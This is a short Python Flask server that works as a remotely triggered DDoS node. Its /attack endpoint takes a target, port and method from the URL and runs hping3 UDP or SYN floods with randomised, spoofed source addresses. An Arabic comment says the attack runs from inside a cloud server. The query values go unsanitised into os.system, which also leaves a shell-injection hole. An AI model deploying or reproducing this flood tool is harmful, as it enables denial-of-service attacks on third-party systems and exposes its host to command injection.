import os
from flask import Flask, request

app = Flask(__name__)

@app.route('/')
def home():
    return "QXXTR Node Active"

@app.route('/attack')
def start_attack():
    target = request.args.get('target')
    port = request.args.get('port')
    method = request.args.get('method', 'udp')
    
    # تنفيذ أمر الهجوم من داخل السيرفر السحابي
    if method == 'udp':
        os.system(f"timeout 60s hping3 --udp -p {port} --flood --rand-source {target}")
    elif method == 'tcp':
        os.system(f"timeout 60s hping3 -S -p {port} --flood --rand-source {target}")
        
    return f"Attack Started on {target}:{port}"

if __name__ == "__main__":
    app.run(host='0.0.0.0', port=int(os.environ.get('PORT', 8080)))
